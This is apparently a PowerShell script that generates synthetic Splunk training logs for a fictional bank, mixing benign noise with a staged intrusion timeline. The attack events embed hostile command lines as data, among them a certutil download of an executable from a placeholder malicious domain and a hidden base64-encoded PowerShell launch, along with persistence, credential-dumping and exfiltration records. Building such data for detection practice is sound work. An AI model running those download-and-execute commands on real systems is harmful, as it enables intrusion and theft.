$outputFile = "C:\Users\a.atef\.gemini\antigravity\scratch\splunk-lab\splunk_apps\lab_config\data\usabank_telemetry.json"
$startDate = (Get-Date).AddDays(-10)

function Get-IsoTime {
    param([datetime]$dt)
    return $dt.ToString("yyyy-MM-ddTHH:mm:ss.fffZ")
}

$events = @()
$users = @("jsmith", "amiller", "bwilson", "cjones", "davisr")

# Generate some noise (500 events)
for ($i=0; $i -lt 500; $i++) {
    $dt = $startDate.AddMinutes($i * 10)
    $user = $users | Get-Random
    $ip = "192.168.1." + (Get-Random -Minimum 10 -Maximum 200)
    
    $rnd = Get-Random -Minimum 1 -Maximum 100
    if ($rnd -lt 40) {
        $events += @{
            time = (Get-IsoTime $dt)
            sourcetype = "XmlWinEventLog:Security"
            source = "WinEventLog:Security"
            EventCode = 4624
            LogonType = 3
            TargetUserName = $user
            IpAddress = $ip
            Computer = "WKS-$user"
        }
    } elseif ($rnd -lt 80) {
        $dest = (Get-Random -Minimum 1 -Maximum 255).ToString() + "." + (Get-Random -Minimum 1 -Maximum 255).ToString() + ".10.10"
        $events += @{
            time = (Get-IsoTime $dt)
            sourcetype = "firewall_traffic"
            source = "fortigate"
            action = "allowed"
            src_ip = $ip
            dest_ip = $dest
            dest_port = 443
            bytes_out = (Get-Random -Minimum 500 -Maximum 5000)
        }
    } else {
        $events += @{
            time = (Get-IsoTime $dt)
            sourcetype = "usabank_app_audit"
            source = "banking_app"
            action = "view_balance"
            user = $user
            http_method = "GET"
            uri = "/api/v1/accounts/summary"
            user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
            session_id = "sess_" + (Get-Random -Minimum 1000 -Maximum 9999)
        }
    }
}

# Generate Attack
$attackStart = $startDate.AddDays(2).AddHours(10)
$payloadCmd = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand "
$maliciousScript = "Write-Host 'Connecting to http://198.51.100.44/stage2.bin...'; Start-Sleep 2"
$encoded = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($maliciousScript))
$fullCmd = $payloadCmd + $encoded

$events += @{
    time = (Get-IsoTime $attackStart)
    sourcetype = "XmlWinEventLog:Sysmon"
    source = "WinEventLog:Sysmon"
    EventCode = 1
    ParentImage = "C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"
    Image = "C:\Windows\System32\cmd.exe"
    CommandLine = "cmd.exe /c certutil.exe -urlcache -split -f http://malicious-domain.com/Invoice_99281.pdf.exe C:\Users\jdoe\AppData\Local\Temp\update.exe"
    User = "USABANK\jdoe"
    Computer = "WKS-JDOE01"
}

$events += @{
    time = (Get-IsoTime $attackStart.AddSeconds(15))
    sourcetype = "XmlWinEventLog:Sysmon"
    source = "WinEventLog:Sysmon"
    EventCode = 1
    ParentImage = "C:\Users\jdoe\AppData\Local\Temp\update.exe"
    Image = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    CommandLine = $fullCmd
    User = "USABANK\jdoe"
    Computer = "WKS-JDOE01"
}

$events += @{
    time = (Get-IsoTime $attackStart.AddMinutes(2))
    sourcetype = "XmlWinEventLog:Sysmon"
    source = "WinEventLog:Sysmon"
    EventCode = 13
    TargetObject = "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater"
    Details = "C:\Users\jdoe\AppData\Local\Temp\update.exe"
    User = "USABANK\jdoe"
    Computer = "WKS-JDOE01"
}

# Beacons
for ($i=1; $i -lt 50; $i++) {
    $events += @{
        time = (Get-IsoTime $attackStart.AddMinutes(5 * $i))
        sourcetype = "firewall_traffic"
        source = "fortigate"
        action = "allowed"
        src_ip = "192.168.1.105"
        dest_ip = "198.51.100.44"
        dest_port = 443
        bytes_out = (Get-Random -Minimum 120 -Maximum 150)
        bytes_in = (Get-Random -Minimum 200 -Maximum 300)
    }
}

$privEscTime = $attackStart.AddDays(1).AddHours(4)
$events += @{
    time = (Get-IsoTime $privEscTime)
    sourcetype = "XmlWinEventLog:Sysmon"
    source = "WinEventLog:Sysmon"
    EventCode = 10
    SourceImage = "C:\Users\jdoe\AppData\Local\Temp\update.exe"
    TargetImage = "C:\Windows\system32\lsass.exe"
    GrantedAccess = "0x1F0FFF"
    User = "NT AUTHORITY\SYSTEM"
    Computer = "WKS-JDOE01"
}

$latMovTime = $privEscTime.AddHours(1)
$events += @{
    time = (Get-IsoTime $latMovTime)
    sourcetype = "XmlWinEventLog:Security"
    source = "WinEventLog:Security"
    EventCode = 4624
    LogonType = 3
    TargetUserName = "svc_itadmin"
    IpAddress = "192.168.1.105"
    Computer = "SRV-JUMP-01"
}

$events += @{
    time = (Get-IsoTime $latMovTime.AddSeconds(30))
    sourcetype = "XmlWinEventLog:Security"
    source = "WinEventLog:Security"
    EventCode = 5140
    ShareName = "\\SRV-JUMP-01\C`$"
    RelativeTargetName = "Windows\Temp\psexec.exe"
    SubjectUserName = "svc_itadmin"
    SourceAddress = "192.168.1.105"
    Computer = "SRV-JUMP-01"
}

$heistTime = $latMovTime.AddHours(2)
$events += @{
    time = (Get-IsoTime $heistTime)
    sourcetype = "usabank_app_audit"
    source = "banking_app"
    action = "wire_transfer"
    user = "svc_itadmin"
    target_account = "ACCT-99887766"
    amount = 5000000.00
    http_method = "POST"
    uri = "/api/v1/transfer/execute"
    user_agent = "python-requests/2.25.1"
    session_id = "sess_h4ck3d_99"
    src_ip = "10.0.50.10"
}

$events += @{
    time = (Get-IsoTime $heistTime.AddMinutes(10))
    sourcetype = "firewall_traffic"
    source = "fortigate"
    action = "allowed"
    src_ip = "10.0.50.10"
    dest_ip = "198.51.100.200"
    dest_port = 443
    bytes_out = 45899200
    bytes_in = 1200
}

# Sort and output
$events = $events | Sort-Object time
$events | ForEach-Object { ConvertTo-Json -InputObject $_ -Compress -Depth 10 } | Out-File -FilePath $outputFile -Encoding utf8
